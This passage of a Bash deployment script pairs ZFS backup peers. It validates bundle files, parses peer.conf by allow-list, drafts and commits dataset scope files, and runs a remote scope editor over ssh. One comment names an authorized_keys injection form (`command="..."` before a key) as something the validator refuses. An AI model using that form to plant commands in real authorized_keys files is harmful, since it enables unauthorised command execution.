            || die "a bundle member declares ${sz} bytes, over the ${PKG_MAX_MEMBER}-byte limit -- peer.conf and pubkey.pub are a few hundred bytes each"
    done <<< "$listing"
}

# Validate and extract ONE private copy, never the caller's path.
#
# The package used to be opened twice -- once by the preflight, once by the
# extraction -- so if it sat in a directory another account can write, the bytes
# that were checked need not be the bytes that got extracted as root. It also
# meant --join-check could never be evidence about a later --join, since each
# reopened the path independently. Copying first collapses both problems: from
# the copy onward there is exactly one artifact, and its SHA-256 is printed so
# the two commands can be compared by hand.
prepare_package() {
    local pkg="$1"
    [ -r "$pkg" ] || die "cannot read bundle: $pkg"
    JOIN_WORKDIR=$(mktemp -d) || die "mktemp -d failed"
    chmod 700 "$JOIN_WORKDIR"
    # GLOBAL, not local: the trap below runs at shell exit, by which time a
    # function-local variable is out of scope -- under `set -u` the trap then
    # dies on an unbound variable and removes nothing at all.
    trap deploy_exit_cleanup EXIT

    local copy="$JOIN_WORKDIR/wsad.tgz"
    # install, not cp: mode and ownership are set as the file is created, so
    # there is no window where it exists with the source's permissions.
    install -m 600 "$pkg" "$copy" || die "could not take a private copy of $pkg"

    PKG_SHA256=$(sha256sum "$copy" 2>/dev/null | cut -d' ' -f1)
    assert_package_members "$copy"
    tar --no-same-owner --no-same-permissions -C "$JOIN_WORKDIR" -xzf "$copy" \
        || die "could not unpack $pkg -- not a valid bundle?"
    local f
    for f in peer.conf pubkey.pub; do
        [ -L "$JOIN_WORKDIR/$f" ] && die "$f in the package is a symlink -- a bundle holds two regular files"
        [ -f "$JOIN_WORKDIR/$f" ] || die "$f did not unpack as a regular file -- refusing to read it"
    done
    parse_peer_conf "$JOIN_WORKDIR/peer.conf"
    validate_peer_conf
    validate_pubkey_file "$JOIN_WORKDIR/pubkey.pub"
}

# --- peer.conf: parsed by allow-list, never executed ------------------------
declare -A PC=()

# Grammar helpers, deliberately narrow. Every one of these values ends up as a
# useradd argument, a ZFS dataset name, a path component or a manifest line, and
# each of those has its own way of turning a surprising character into a
# surprise.
# A character allow-list is not a grammar. These values are handed to `zfs
# list`, `zfs create` and `zfs allow`, where a leading '-' is an OPTION no
# amount of quoting turns back into a name -- the same trap delsnaps.sh already
# hit once and fixed with `--`, which had not propagated here. Dot segments are
# refused for the same reason a path library refuses them: '.' and '..' are
# navigation, not names, and this contract has no use for either.
# pc_is_dataset / pc_is_account / pc_is_label / pc_is_port moved to lib-scope.sh
# (sourced at the top of this file): the scope file needs exactly these rules,
# and a second correct implementation is still a second thing to keep correct.


parse_peer_conf() {
    local file="$1" line key val n=0
    while IFS= read -r line || [ -n "$line" ]; do
        n=$((n + 1))
        # A package written on a CRLF box is a format problem to report, not a
        # stray \r to carry into a username.
        line="${line%$'\r'}"
        case "$line" in ''|'#'*) continue ;; esac
        case "$line" in *=*) ;; *) die "peer.conf line $n is not a KEY=VALUE assignment: '$line'" ;; esac
        key="${line%%=*}"
        val="${line#*=}"
        case "$key" in
            PEER_CONF_ROLE|PEER_CONF_DATASETS|PEER_CONF_TARGET|PEER_CONF_AS|\
            PEER_CONF_MODE|PEER_CONF_ACCOUNT|PEER_CONF_PORT|PEER_CONF_INITIATOR_LABEL|\
            PEER_CONF_REMOTE_JOIN|PEER_CONF_REQUESTED|PEER_CONF_INITIATOR_ID) ;;
            *) die "peer.conf line $n has unknown key '$key' -- a bundle has a fixed set of keys and anything else means the package was not produced by --pair" ;;
        esac
        [ -z "${PC[$key]+x}" ] || die "peer.conf has '$key' twice (line $n) -- refusing to guess which one was meant"
        # One optional layer of double quotes, as --pair writes for DATASETS.
        case "$val" in
            \"*\") val="${val#\"}"; val="${val%\"}" ;;
        esac
        # Nothing that only matters when a string is EXECUTED has any business
        # in a file that is only ever read.
        case "$val" in
            *[\"\'\\\$\`]*) die "peer.conf value for '$key' contains a quote, backslash, \$ or backtick -- these have no meaning in a value that is never executed, and every reason to be there is a bad one" ;;
            *[!\ [:print:]]*) die "peer.conf value for '$key' contains a control character" ;;
        esac
        PC["$key"]="$val"
    done < "$file"
}

validate_peer_conf() {
    local k ds mode
    for k in PEER_CONF_ROLE PEER_CONF_ACCOUNT PEER_CONF_AS \
             PEER_CONF_INITIATOR_LABEL; do
        [ -n "${PC[$k]:-}" ] || die "peer.conf is missing $k (or it is empty) -- not a valid bundle"
    done
    case "${PC[PEER_CONF_ROLE]}" in
        pull|push) ;;
        *) die "peer.conf PEER_CONF_ROLE='${PC[PEER_CONF_ROLE]}' -- must be 'pull' or 'push'" ;;
    esac
    case "${PC[PEER_CONF_AS]}" in
        root|delegated) ;;
        *) die "peer.conf PEER_CONF_AS='${PC[PEER_CONF_AS]}' -- must be 'root' or 'delegated'" ;;
    esac

    # REV-20260802-033 slice 5 (F1): PEER_CONF_MODE is the alternative to a
    # named dataset list for a pull relationship -- validated before the
    # target/dataset rules below, since it decides what those rules require.
    # A package that predates this slice has no such key at all
    # (parse_peer_conf leaves PC[PEER_CONF_MODE] unset), so mode="" and every
    # rule below falls through to the exact behaviour this replaces.
    mode="${PC[PEER_CONF_MODE]:-}"
    if [ -n "$mode" ]; then
        case "$mode" in
            backup|sync) ;;
            *) die "peer.conf PEER_CONF_MODE='$mode' -- must be 'backup' or 'sync'" ;;
        esac
        [ "${PC[PEER_CONF_ROLE]}" = "pull" ] \
            || die "peer.conf PEER_CONF_MODE='$mode' with PEER_CONF_ROLE='${PC[PEER_CONF_ROLE]}' -- mode only applies to a pull relationship"
        [ -z "${PC[PEER_CONF_DATASETS]:-}" ] \
            || die "peer.conf carries both PEER_CONF_MODE and PEER_CONF_DATASETS -- these are alternative ways of choosing what to back up, and a package must use exactly one, never both"
        if [ "$mode" = "sync" ] && [ -n "${PC[PEER_CONF_TARGET]:-}" ]; then
            die "peer.conf PEER_CONF_MODE='sync' but PEER_CONF_TARGET='${PC[PEER_CONF_TARGET]}' is set -- sync reproduces source paths at the same paths on the collector, so a package must not carry a target for it"
        fi
    fi

    # LAB6 pass 7 F-1. PEER_CONF_REQUESTED is what the collector NAMED, and it
    # is only meaningful where the dataset LIST was deferred: with
    # PEER_CONF_DATASETS the request IS the list, and without a mode there is
    # no deferral to narrow. Refusing both combinations keeps exactly one
    # reading of "what was asked for" in any valid package -- the property that
    # makes the mode/datasets pair safe in the first place.
    if [ -n "${PC[PEER_CONF_REQUESTED]:-}" ]; then
        [ -n "$mode" ] \
            || die "peer.conf carries PEER_CONF_REQUESTED without PEER_CONF_MODE -- a request only narrows a scope whose dataset list was deferred to this host; without a mode the list is PEER_CONF_DATASETS and there is nothing to narrow"
        [ -z "${PC[PEER_CONF_DATASETS]:-}" ] \
            || die "peer.conf carries both PEER_CONF_REQUESTED and PEER_CONF_DATASETS -- the datasets ARE the request in that form, so a package must never carry both"
        for ds in ${PC[PEER_CONF_REQUESTED]}; do
            pc_is_dataset "$ds" \
                || die "peer.conf PEER_CONF_REQUESTED contains '$ds', which is not a valid ZFS dataset name"
        done
    fi

    # Target is required unless mode already decided its shape: sync forbids
    # it above, backup leaves it to the collector's own default (resolved
    # before --pair ever runs, per F1) -- this is the one field whose
    # requirement genuinely depends on mode, everything else below is
    # unchanged from before this slice.
    if [ -z "$mode" ]; then
        [ -n "${PC[PEER_CONF_TARGET]:-}" ] || die "peer.conf is missing PEER_CONF_TARGET (or it is empty) -- not a valid bundle"
    fi
    if [ -n "${PC[PEER_CONF_TARGET]:-}" ]; then
        pc_is_dataset "${PC[PEER_CONF_TARGET]}" \
            || die "peer.conf PEER_CONF_TARGET='${PC[PEER_CONF_TARGET]}' is not a valid ZFS dataset name"
    fi
    pc_is_account "${PC[PEER_CONF_ACCOUNT]}" \
        || die "peer.conf PEER_CONF_ACCOUNT='${PC[PEER_CONF_ACCOUNT]}' is not a valid account name (this string is passed to useradd)"
    pc_is_label "${PC[PEER_CONF_INITIATOR_LABEL]}" \
        || die "peer.conf PEER_CONF_INITIATOR_LABEL='${PC[PEER_CONF_INITIATOR_LABEL]}' is not a valid label (it becomes a path component)"
    case "${PC[PEER_CONF_INITIATOR_ID]-unset}" in
        unset) ;;
        *) [[ "${PC[PEER_CONF_INITIATOR_ID]}" =~ ^[0-9a-f]{16}$ ]] \
               || die "peer.conf PEER_CONF_INITIATOR_ID='${PC[PEER_CONF_INITIATOR_ID]}' is not 16 lowercase hex digits" ;;
    esac
    # REV-20260802-033 slice 9 / U10: present only when --pair --join-remotely
    # wrote this package -- a fixed literal, not a free-form claim, since all
    # it needs to say is "yes". A package that predates this slice has no such
    # key (parse_peer_conf leaves it unset), so absent reads the same as "no".
    if [ -n "${PC[PEER_CONF_REMOTE_JOIN]:-}" ] && [ "${PC[PEER_CONF_REMOTE_JOIN]}" != "yes" ]; then
        die "peer.conf PEER_CONF_REMOTE_JOIN='${PC[PEER_CONF_REMOTE_JOIN]}' -- must be 'yes' or absent"
    fi
    if [ -n "${PC[PEER_CONF_PORT]:-}" ]; then
        pc_is_port "${PC[PEER_CONF_PORT]}" \
            || die "peer.conf PEER_CONF_PORT='${PC[PEER_CONF_PORT]}' is not a port number in 1..65535"
    fi
    for ds in ${PC[PEER_CONF_DATASETS]:-}; do
        pc_is_dataset "$ds" || die "peer.conf PEER_CONF_DATASETS contains '$ds', which is not a valid ZFS dataset name"
    done
    if [ "${PC[PEER_CONF_ROLE]}" = "pull" ] && [ -z "${PC[PEER_CONF_DATASETS]:-}" ] && [ -z "$mode" ]; then
        die "peer.conf declares role=pull but lists no datasets and no mode -- there would be nothing to delegate (either --peer-datasets=\"...\" or --mode=backup|sync is required)"
    fi
}

# Exactly ONE public key, and one that cannot smuggle authorized_keys options.
# `command="..." ssh-ed25519 AAAA...` is a perfectly well-formed authorized_keys
# line; requiring the record to START with a key type is what refuses it.
validate_pubkey_file() {
    local f="$1" lines first
    # Not `grep -c ... || echo 0`: grep -c PRINTS 0 and exits 1 when it matches
    # nothing, so the fallback appends a SECOND zero and $lines arrives as two
    # lines instead of one -- the arithmetic below then errors out before the
    # die can explain anything. Same defect bit the digest on three hosts.
    lines=$(awk '/[^[:space:]]/ { n++ } END { print n + 0 }' "$f" 2>/dev/null)
    [ "$lines" -eq 1 ] || die "pubkey.pub must hold exactly one public key, found $lines non-blank lines"
    first=$(grep -m1 '[^[:space:]]' "$f")
    case "$first" in
        ssh-ed25519\ *|ssh-rsa\ *|ecdsa-sha2-nistp256\ *|ecdsa-sha2-nistp384\ *|\
        ecdsa-sha2-nistp521\ *|sk-ssh-ed25519@openssh.com\ *|sk-ecdsa-sha2-nistp256@openssh.com\ *) ;;
        *) die "pubkey.pub does not start with a public key type -- an authorized_keys options prefix (command=\"...\", environment=\"...\") is not accepted here" ;;
    esac
    case "$first" in
        *[!\ [:print:]]*) die "pubkey.pub contains a control character" ;;
    esac
    ssh-keygen -lf "$f" >/dev/null 2>&1 \
        || die "pubkey.pub is not a public key OpenSSH can read"
}

# PEER_STATE_DIR/PEER_KEY_DIR and the path helpers built on them (peer_label,
# peer_manifest_path, peer_scope_path, peer_scope_granted_hash_path,
# local_keyfile_path, local_knownhosts_path) were defined here until
# 2026-09-03; they live in lib-pairing.sh now, sourced at the top of this
# file, so do_commit_scope_check's pre-root-check dispatch still finds them.
# peer_label takes the address as an argument: the one --peer-driven caller
# is do_pair, which passes $PEER_HOST.

# remote_scope_stage <label> <host> <port> <scope-path> -- REV-20260804-037
# F1: the draft/edit/check substage of --join-remotely's scope editor,
# extracted to its own function so it is independently testable (sed-range,
# same technique test/draftscope already uses for do_draft_scope) with a
# stubbed ssh -- this is ordinary shell control flow over an already-pinned
# link, not the zfs allow/unallow trust semantics this project deliberately
# leaves to live verification only.
#
# Runs over ssh -t on the peer: drafts the scope ONLY if it does not exist
# yet, opens $VISUAL/$EDITOR/vi on it, and on a clean editor exit runs the
# NON-GRANTING --commit-scope-check as proof the file the editor produced
# actually parses -- before this function's caller may call the scope
# "edited and ready". Exit codes:
#   0  scope exists (or was freshly drafted), edited, and passes the check
#   2  --draft-scope failed -- stopped before the editor, no file created
#   3  the editor itself exited non-zero
#   4  --commit-scope-check failed on the file the editor produced
#   5  no terminal here, so the scope was drafted but NOT reviewed (P6)
#   *  ssh/transport failure (host unreachable, session killed, etc.)
#
# P6, measured in the 2026-08-20 campaign: with no terminal on this side, the
# `ssh -t` below still allocated a pty on the peer and vi opened into nobody.
# Eight minutes, a swap file left behind, the whole enrolment stalled -- and
# what ended it was a timeout imposed from outside, not this code.
#
# The gate is local, and it has to be: `-t` forces a pty on the peer whether or
# not a human exists here, so asking the peer is asking the wrong end. Same
# `[ -t 0 ]` shape as the O14 fix on --join, for the same reason -- an editor is
# a conversation, and there is nobody to have it with.
#
# The terminal test is its own function for one reason: test/joinremote drives
# remote_scope_stage directly, and CI never has a tty, so with `[ -t 0 ]` inline
# the three editor paths (runs / fails / post-check fails) became unreachable --
# the gate would have silently deleted its own test coverage. A one-line
# function is overridable; an inline condition is not.
have_terminal() { [ -t 0 ]; }

remote_scope_stage() {
    local label="$1" host="$2" port="$3" scope="$4"
    local can_edit=0; have_terminal && can_edit=1
    local remote_script
    remote_script=$(cat <<EOF2
set -u
cd $REPO_DIR || { echo "cannot cd into $REPO_DIR on this peer -- is deploy.sh deployed at its usual path?" >&2; exit 1; }
SCOPE="$scope"
CAN_EDIT=$can_edit
if [ -e "\$SCOPE" ]; then
    echo "existing scope file found at \$SCOPE -- opening it directly, no draft"
else
    if ! ./deploy.sh --draft-scope=$label; then
        echo "draft-scope failed for label '$label' (see error above) -- stopping before the editor; no scope file was created" >&2
        exit 2
    fi
fi
if [ "\$CAN_EDIT" -ne 1 ]; then
    echo "the scope is drafted at \$SCOPE, but this run has no terminal, so it has NOT been reviewed." >&2
    echo "A scope is a consent document; opening an editor with nobody at it does not produce consent." >&2
    echo "On this peer ($host), read it, narrow it to what you actually want to hand over, then commit it:" >&2
    echo "    \${EDITOR:-vi} \$SCOPE" >&2
    echo "    cd $REPO_DIR && ./deploy.sh --commit-scope=$label" >&2
    echo "Nothing was granted." >&2
    exit 5
fi
\${VISUAL:-\${EDITOR:-vi}} "\$SCOPE"
ec=\$?
if [ "\$ec" -ne 0 ]; then
    echo "editor exited \$ec -- not treating the scope as edited" >&2
    exit 3
fi
if ! ./deploy.sh --commit-scope-check=$label; then
    echo "scope at \$SCOPE failed --commit-scope-check after editing (see error above) -- fix it manually before committing" >&2
    exit 4
fi
echo "scope for '$label' is valid and ready for local --commit-scope=$label"
exit 0
EOF2
)
    # -t only when there IS a terminal to attach it to. Asking for a pty from a
    # session that has none is how the peer ended up running vi for nobody.
    if [ "$can_edit" -eq 1 ]; then
        ssh -t -o UserKnownHostsFile=/root/.ssh/known_hosts -o StrictHostKeyChecking=yes \
            -p "$port" "root@$host" "$remote_script"
    else
        ssh -n -o UserKnownHostsFile=/root/.ssh/known_hosts -o StrictHostKeyChecking=yes \
            -p "$port" "root@$host" "$remote_script"
    fi
}

# peer_scope_granted_hash_path (ENROLMENT-AGREED-2026-08-02 T3, the sha256
# sidecar --commit-scope grants from) lives in lib-pairing.sh.

# REV-20260802-033 slice 4: names Proxmox's own installer-created system
# datasets, checked against a depth-1 dataset's LAST path component only --
# never a prefix/substring match, so a real workload named e.g. "rootfs" or
# "swap-backups" is never mistaken for the boot environment or swap zvol.
# Deliberately short and explicit rather than a clever heuristic: F2's
# example roots (rpool/data, rpool/olds, hdd/LXC) are ordinary names this
# census must NOT catch, and the failure mode of catching one is silent data
# loss from a backup relationship that never existed. Add a name here, and
# only here, if a future Proxmox default needs excluding by default -- the
# full inventory below still lists it either way, so nothing is ever hidden,
# only left inactive until an operator opts in by hand.
DRAFT_SCOPE_SYSTEM_NAMES="ROOT swap"

draft_scope_is_system() {   # <depth-1 dataset name>
    local base="${1##*/}" n
    for n in $DRAFT_SCOPE_SYSTEM_NAMES; do
        [ "$base" = "$n" ] && return 0
    done
    return 1
}

# ENROLMENT-AGREED-2026-08-02 T5: a rough census of snapshot NAME FAMILIES
# actually present on this host, printed as comments alongside the
# inventory. Purely informational -- nothing here drives any decision in
# this script, so the prefix derived below only needs to be useful to a
# human reading the file, not exact. Strips a trailing date (this project's
# own automated_* convention) or a run of 6+ digits (epoch-stamped names
# like Proxmox's __replicate_..._<epoch>__) and treats what is left as the
# family; a name with neither (vzdump, __migration__) is its own family
# verbatim.
draft_scope_snapshot_census() {   # <pool>...
    local pool name prefix fam n
    local -A counts=()
    for pool in "$@"; do
        while IFS= read -r name; do
            [ -n "$name" ] || continue
            prefix=$(printf '%s' "$name" | sed -E 's/[0-9]{4}-[0-9]{2}-[0-9]{2}.*$//; s/[0-9]{6,}.*$//')
            [ -n "$prefix" ] || prefix="$name"
            counts["$prefix"]=$(( ${counts["$prefix"]:-0} + 1 ))
        done < <(zfs list -H -o name -t snapshot -r -- "$pool" 2>/dev/null | sed 's/^[^@]*@//')
    done
    if [ "${#counts[@]}" -eq 0 ]; then
        echo "# (no snapshots found)"
        return 0
    fi
    for fam in "${!counts[@]}"; do
        printf '%s\t%s\n' "$fam" "${counts[$fam]}"
    done | sort | while IFS=$'\t' read -r fam n; do
        printf '# %-40s %s snapshot(s)\n' "$fam" "$n"
    done
}

# do_draft_scope_check -- everything --draft-scope validates before it is
# willing to write anything: manifest exists, describes a delegated PULL peer
# (same shape as do_commit_scope_check -- a scope file only ever applies
# there), and the target file does not already exist. The last one is not a
# technicality: overwriting a file an operator may already be mid-edit on
# would be exactly the kind of silent clobber this project refuses elsewhere.
DRAFT_SCOPE_SFILE=""; DRAFT_SCOPE_ACCOUNT=""
do_draft_scope_check() {
    local label="$1" mpath sfile
    [ -n "$label" ] || die "internal: do_draft_scope_check needs a label"
    mpath=$(peer_manifest_path "$label")
    [ -r "$mpath" ] || die "no pairing manifest for '$label' at $mpath -- run --join first"
    record_load manifest "$mpath"
    [ "${PEER_JOIN_AS:-}" != root ] \
        || die "'$label' joined with --as=root -- root already has full authority on this host, there is nothing to scope"
    [ "${PEER_JOIN_ROLE:-}" = pull ] \
        || die "'$label' is role=${PEER_JOIN_ROLE:-?} -- a scope file only applies to the PULL side (this host as the data source)"
    [ -n "${PEER_JOIN_ACCOUNT:-}" ] || die "internal: manifest for '$label' has no account recorded"
    sfile=$(peer_scope_path "$label")
    if [ -e "$sfile" ]; then
        die "$sfile already exists -- refusing to overwrite it (an operator may be mid-edit). Edit it directly, or remove it manually first if you really want a fresh draft."
    fi
    DRAFT_SCOPE_SFILE="$sfile"
    DRAFT_SCOPE_ACCOUNT="$PEER_JOIN_ACCOUNT"
    return 0
}

# do_draft_scope -- F1/F2's "discovery happens on the source" requirement.
# Inventories every real pool on THIS host and writes an editable
# lib-scope.sh file: an ACTIVE section (one [dataset:] per non-system dataset
# one level below each pool, include_parent=no/include_children=yes -- F2
# owner decision #6/#7) plus the complete inventory as comments, so an
# operator can select one explicit leaf instead of an entire branch (F2
# acceptance criterion). Never executes anything from the result -- this
# writes lib-scope.sh's own grammar, the same file --commit-scope later reads
# as pure data.
do_draft_scope() {
    local label="$1"
    do_draft_scope_check "$label"
    local sfile="$DRAFT_SCOPE_SFILE" account="$DRAFT_SCOPE_ACCOUNT"

    local -a pools=()
    while IFS= read -r p; do [ -n "$p" ] && pools+=("$p"); done \
        < <(zpool list -H -o name 2>/dev/null | sort)
    [ "${#pools[@]}" -gt 0 ] || die "no ZFS pools found on this host -- nothing to draft"

    # The consent document must default to the REQUEST, not to the estate.
    # Found live 2026-08-17 (lab3): the collector asked for exactly one
    # dataset (--datasets=hdd/lab3/src), yet the draft's ACTIVE section
    # proposed every top-level branch on this host -- production VM disks
    # included. An operator who signs that draft as-is grants far more than
    # was ever requested, and the whole point of the source-side commit is
    # that what gets signed is what was meant. The join manifest already
    # records what the collector asked for (PEER_JOIN_DATASETS), so when it
    # names datasets, the ACTIVE section is exactly those -- still editable,
    # still committed by the operator, with the full inventory kept below as
    # the menu for widening BY HAND. A pre-join --draft-scope has no manifest
    # and keeps the branch-inventory default, which is the correct "nobody
    # asked for anything specific yet" answer.
    #
    # LAB6 pass 7 F-1 (2026-08-22): that used to be said of mode-based (sync)
    # joins too, and for a bare `add-client --mode=sync` it is still true. It
    # was NOT true for the one-command form: `--source=HOST:DATASET --mode=sync`
    # names a dataset and the enrolment dropped it, so the source drafted from
    # an empty request -- measured live, an enrolment naming hdd/lab6chain
    # produced an ACTIVE section covering hdd/vm-disks (5.39T of production VM
    # disks, the OpenVPN gateway among them) and rpool/data, with "run
    # --commit-scope" printed as the next step. PEER_JOIN_REQUESTED now carries
    # what was named. It narrows the DRAFT and nothing else: the dataset list
    # for a mode-based relationship is still whatever this host COMMITS, the
    # inventory is still printed below for widening by hand, and a package
    # without the field (older collector, or a genuinely unnamed request) draws
    # the whole-estate draft exactly as before.
    local -a active=()
    local pool ds
    local mpath_draft PEER_JOIN_DATASETS="" PEER_JOIN_REQUESTED=""
    mpath_draft=$(peer_manifest_path "$label")
    if [ -r "$mpath_draft" ]; then
        record_load manifest "$mpath_draft"
    fi
    # The two are alternatives by construction (validate_peer_conf refuses a
    # package carrying both), so this is a choice between them, not a merge.
    local named="$PEER_JOIN_DATASETS" named_kind="PEER_JOIN_DATASETS"
    if [ -z "$named" ] && [ -n "$PEER_JOIN_REQUESTED" ]; then
        named="$PEER_JOIN_REQUESTED"; named_kind="PEER_JOIN_REQUESTED"
    fi
    local from_request=0
    if [ -n "$named" ]; then
        # LAB6-F1 (2026-08-21): NAMED IS WANTED. When the active stanzas come
        # from an explicit request, the operator typed each of these names, and
        # the container heuristic below ("a dataset with children is a branch,
        # send only what is under it") silently excluded the parent -- so a
        # request for hdd/lab6/tree drafted a scope whose own text said the
        # data ON tree stays behind. The heuristic remains right for the
        # whole-estate draft, where nobody named anything and containers
        # abound; for a request it overrode the one thing that was actually
        # said.
        from_request=1
        for ds in $named; do
            zfs list -H -o name -- "$ds" >/dev/null 2>&1 \
                || die "the collector requested '$ds' ($named_kind in $mpath_draft), but no such dataset exists on this host -- refusing to draft a scope around a request that cannot be satisfied"
            active+=("$ds")
        done
    else
        for pool in "${pools[@]}"; do
            while IFS= read -r ds; do
                [ -n "$ds" ] || continue
                [ "$ds" = "$pool" ] && continue
                draft_scope_is_system "$ds" && continue
                active+=("$ds")
            done < <(zfs list -H -o name -r -d 1 -- "$pool" 2>/dev/null | sort)
        done
    fi
    [ "${#active[@]}" -gt 0 ] \
        || die "every dataset found is a pool root or a known system dataset (${DRAFT_SCOPE_SYSTEM_NAMES}) -- nothing to activate by default. Edit $sfile's inventory section manually once it exists, or check this host's pool layout."

    local tmp; tmp=$(mktemp) || die "mktemp failed"
    {
        printf '# Scope file for peer '"'"'%s'"'"' -- generated by deploy.sh --draft-scope.\n' "$label"
        printf '# Account: %s\n' "$account"
        printf '# Generated: %s\n' "$(date '+%Y-%m-%d %H:%M:%S %Z')"
        echo "#"
        echo "# Edit the ACTIVE section below (add/remove/replace [dataset:] stanzas --"
        echo "# copy an entry from the inventory further down for one explicit leaf"
        echo "# instead of a whole branch), then run:"
        printf '#   deploy.sh --commit-scope=%s\n' "$label"
        echo "#"
        echo "# Grammar (lib-scope.sh):"
        echo "#   [dataset:<pool/path>]"
        echo "#       include_parent   = yes | no"
        echo "#       include_children = yes | no"
        echo "#       exclude          = <pool/path>   (repeatable)"
        echo "#       exclude_tree     = <pool/path>   (repeatable)"
        echo "#"
        echo "# This file is transferred and read as DATA -- never executed. Malformed"
        echo "# or ambiguous input fails --commit-scope closed; nothing here runs a shell."
        echo
        # `include_parent = no` describes a BRANCH: back up what is under this
        # path, not the path itself. That is the right default for a container
        # like hdd/vm-disks, and it selects NOTHING for a dataset that has no
        # children -- the draft then commits to an empty grant and the operator
        # meets "selects nothing that exists on this host". Correct (it fails
        # closed) and useless as a starting point, because the obvious reading of
        # a stanza naming a leaf is "back up this".
        #
        # Measured live on pve2, 2026-08-14: a freshly created leaf dataset
        # drafted this way, and the guided join refused until the line was
        # changed by hand -- on the very path issue #9 says needs no hand editing.
        #
        # So the draft states the intent that matches the shape: a dataset with
        # children keeps the branch default, a leaf includes itself. Both remain
        # editable, and neither is inferred at commit time -- the file still says
        # exactly what will be granted.
        for ds in "${active[@]}"; do
            printf '[dataset:%s]\n' "$ds"
            # A REQUESTED dataset always includes itself: the operator named it,
            # and naming is wanting (LAB6-F1). The branch heuristic applies only
            # to the estate draft, where the stanzas are proposals, not asks.
            if [ "$from_request" -eq 0 ] \
               && zfs list -H -o name -r -- "$ds" 2>/dev/null | grep_q -v "^${ds}$"; then
                echo "include_parent = no"
            else
                echo "include_parent = yes"
            fi
            echo "include_children = yes"
            echo
        done
        echo "# =========================================================="
        echo "# Full inventory -- informational. Copy/uncomment/edit a line above as a"
        echo "# [dataset:] stanza to select one explicit leaf, a single VM disk, or"
        echo "# another branch instead of the defaults above."
        echo "# Source: zfs list -H -o name,type,used,refer,mountpoint -r"
        echo "# =========================================================="
        for pool in "${pools[@]}"; do
            zfs list -H -o name,type,used,refer,mountpoint -r -- "$pool" 2>/dev/null \
                | sort | while IFS= read -r line; do printf '# %s\n' "$line"; done
        done
        echo "# =========================================================="
        echo "# Snapshot families seen on this host -- informational"
        echo "# (ENROLMENT-AGREED-2026-08-02 T5). A collector generating a job"
        echo "# from this scope protects its OWN reserved prefixes"
        echo "# (__replicate_, __migration__, vzdump) on its copies regardless of"
        echo "# this list; it exists so an operator editing this file can see"
        echo "# what is actually here, not guess."
        echo "# =========================================================="
        draft_scope_snapshot_census "${pools[@]}"
    } > "$tmp"

    # World-readable (matches this project's existing convention for
    # /etc/zfs-snapshot-all/'s other config files -- see
    # assert_config_readable_by_target's own comment on the parent
    # directory). Set on $tmp, before the rename, so $sfile never exists at
    # its final path with mktemp's default 600: the collector's delegated
    # account needs to read this file over ssh later (slice 6's fetch step)
    # and does not run as root or as whoever ran --draft-scope.
    chmod 0644 "$tmp" 2>/dev/null
    if ! mv -f "$tmp" "$sfile"; then
        rm -f "$tmp"
        die "could not write $sfile"
    fi
    # WHAT THIS DRAFT WAS BUILT FROM, recorded beside it.
    #
    # A draft is reused on a later --join rather than regenerated, which is
    # right: it is a consent document the administrator may have edited by
    # hand, and silently rebuilding it would throw those edits away. But the
    # collector's request can change between attempts -- re-run add-client with
    # --datasets, hand over a new package -- and then the acceptance screen
    # showed the CURRENT request beside a count and a grant computed from the
    # STALE draft. Measured on pve9, 2026-08-29: "the collector asked for
    # hdd/movelab/src" printed directly above "acceptance grants rights on 9
    # dataset(s)", with nothing saying the draft predated the request.
    #
    # A sidecar rather than a line in the file: the scope file is hashed and
    # enumerated, and a header comment would have to be excluded from both.
    printf '%s
' "$named" > "$sfile.request" 2>/dev/null         || die "drafted the scope but could not record the request it was built from ($sfile.request) -- refusing to leave a draft whose origin cannot be checked on the next run"
    log "drafted $sfile: ${#active[@]} active dataset(s) from ${#pools[@]} pool(s)"
    log "scope draft is ready for review"
}

# do_join_check -- everything --join does to a package before it is willing to
# believe it, and then nothing. Prints the normalised values so a legitimate
# package can be inspected, and exits non-zero on the first thing it does not
# like. Useful on its own (look before you run it as root on a box that trusts
# nobody), and it is what makes the trust boundary testable without root.
do_join_check() {
    [ -n "$JOIN_PACKAGE" ] || die "--join-check needs a package path"
    prepare_package "$JOIN_PACKAGE"
    echo "package OK: $JOIN_PACKAGE"
    printf '  %-26s %s
' "sha256" "${PKG_SHA256:-?}"
    local k
    for k in PEER_CONF_ROLE PEER_CONF_AS PEER_CONF_MODE PEER_CONF_ACCOUNT PEER_CONF_TARGET              PEER_CONF_DATASETS PEER_CONF_PORT PEER_CONF_INITIATOR_LABEL PEER_CONF_REMOTE_JOIN; do
        printf '  %-26s %s
' "$k" "${PC[$k]:-}"
    done
    printf '  %-26s %s
' "pubkey" "$(pubkey_fingerprint "$JOIN_WORKDIR/pubkey.pub")"
    return 0
}

# do_commit_scope_check -- everything --commit-scope validates before it is
# willing to touch ZFS, and then nothing: manifest exists, describes a
# delegated PULL peer (the only shape a scope file applies to -- see
# lib-scope.sh's header), and the scope file itself parses. No root, no `zfs`
# command run here, same shape and same reason as do_join_check: this is what
# makes the file-format half of --commit-scope testable without root or a
# real pool. The dataset-walk-and-grant half genuinely needs both and is not
# reachable from here -- see do_commit_scope.
#
# Leaves SCOPE_ROOTS/etc (from lib-scope.sh's scope_read) and three globals
# populated for do_commit_scope to continue from, so the manifest is read
# exactly once.
COMMIT_SCOPE_MPATH=""; COMMIT_SCOPE_SFILE=""; COMMIT_SCOPE_ACCOUNT=""
do_commit_scope_check() {
    local label="$1" mpath sfile
    [ -n "$label" ] || die "internal: do_commit_scope_check needs a label"
    mpath=$(peer_manifest_path "$label")
    [ -r "$mpath" ] || die "no pairing manifest for '$label' at $mpath -- run --join first"
    record_load manifest "$mpath"
    [ "${PEER_JOIN_AS:-}" != root ] \
        || die "'$label' joined with --as=root -- root already has full authority on this host, there is nothing to grant"
    [ "${PEER_JOIN_ROLE:-}" = pull ] \
        || die "'$label' is role=${PEER_JOIN_ROLE:-?} -- a scope commit only grants the PULL side (this host as the data source); a push peer's account is granted receive access directly at --join time, on the target root named in its own manifest"
    [ -n "${PEER_JOIN_ACCOUNT:-}" ] || die "internal: manifest for '$label' has no account recorded"
    sfile=$(peer_scope_path "$label")
    [ -r "$sfile" ] \
        || die "no scope file for '$label' at $sfile -- create it manually first (see lib-scope.sh's header for the grammar), then re-run --commit-scope"
    scope_read "$sfile" || die "scope file $sfile: $SCOPE_ERR"
    COMMIT_SCOPE_MPATH="$mpath"
    COMMIT_SCOPE_SFILE="$sfile"
    COMMIT_SCOPE_ACCOUNT="$PEER_JOIN_ACCOUNT"
    return 0
}

# --join-check validates a package and exits. It changes nothing, reads nothing
# outside the package, and therefore has no reason to demand root -- which also
# makes the trust boundary testable on any machine, instead of only on a host
